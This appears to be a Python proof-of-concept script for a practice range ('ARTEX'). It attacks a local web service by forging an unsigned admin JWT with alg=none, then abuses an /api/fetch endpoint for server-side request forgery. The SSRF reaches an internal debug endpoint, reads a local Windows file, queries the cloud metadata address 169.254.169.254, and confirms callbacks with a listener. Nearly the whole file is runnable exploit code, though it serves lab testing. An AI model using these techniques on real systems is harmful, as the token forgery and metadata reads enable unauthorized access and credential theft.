#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SSRF proof-of-concept for ARTEX range (target 8899 stale -> actual 8890)."""
import base64, json, socket, threading, http.server, urllib.error, urllib.request

OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # never use env proxy

def get(url, headers=None, timeout=8):
    req = urllib.request.Request(url, headers=headers or {})
    try:
        with OPENER.open(req, timeout=timeout) as r:
            return r.status, r.read(4096).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(4096).decode("utf-8", "replace")
    except Exception as e:
        return None, "%s: %s" % (type(e).__name__, e)

def b64(o):
    return base64.urlsafe_b64encode(json.dumps(o).encode()).rstrip(b"=").decode()

JWT_NONE = b64({"alg": "none"}) + "." + b64({"sub": "admin"}) + "."

print("== 1) direct TCP connect to 8899 ==")
try:
    s = socket.create_connection(("127.0.0.1", 8899), timeout=3); s.close()
    print("8899 OPEN")
except Exception as e:
    print("8899 connect failed:", type(e).__name__, e)

print("\n== 2) direct TCP connect to 8890 ==")
try:
    s = socket.create_connection(("127.0.0.1", 8890), timeout=3); s.close()
    print("8890 OPEN")
except Exception as e:
    print("8890 connect failed:", type(e).__name__, e)

BASE = "http://127.0.0.1:8890"
print("\n== 3) GET / (level fingerprint) ==")
print(get(BASE + "/")[0], get(BASE + "/")[1])
print("\n== 4) GET /api/openapi.json ==")
st, body = get(BASE + "/api/openapi.json"); print(st, body[:600])

AUTH = {"Authorization": "Bearer " + JWT_NONE}
print("\n== 5) no-auth /api/fetch -> expect 401 ==")
print(get(BASE + "/api/fetch?url=http://127.0.0.1:8890/health")[0])
print("== 6) with JWT alg=none /api/fetch -> /health ==")
print(get(BASE + "/api/fetch?url=http://127.0.0.1:8890/health", AUTH))
print("== 7) SSRF -> internal-only /api/internal/debug (direct is 403) ==")
print("direct:", get(BASE + "/api/internal/debug")[0:2])
print("via fetch:", get(BASE + "/api/fetch?url=http://127.0.0.1:8890/api/internal/debug", AUTH))
print("== 8) SSRF -> file:// ==")
print(get(BASE + "/api/fetch?url=file:///c:/windows/win.ini", AUTH))
print("== 9) SSRF -> cloud metadata ==")
print(get(BASE + "/api/fetch?url=http://169.254.169.254/latest/meta-data/", AUTH, timeout=10))

hits = []
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        hits.append((self.path, dict(self.headers)))
        self.send_response(200); self.end_headers(); self.wfile.write(b"oast-ok")
    def log_message(self, *a): pass

srv = http.server.HTTPServer(("127.0.0.1", 0), H)
port = srv.server_address[1]
threading.Thread(target=srv.serve_forever, daemon=True).start()
print("\n== 10) OAST listener on 127.0.0.1:%d ==" % port)
print(get(BASE + "/api/fetch?url=http://127.0.0.1:%d/oast/ssrf-proof?x=1" % port, AUTH))
print("OAST hits:", hits)
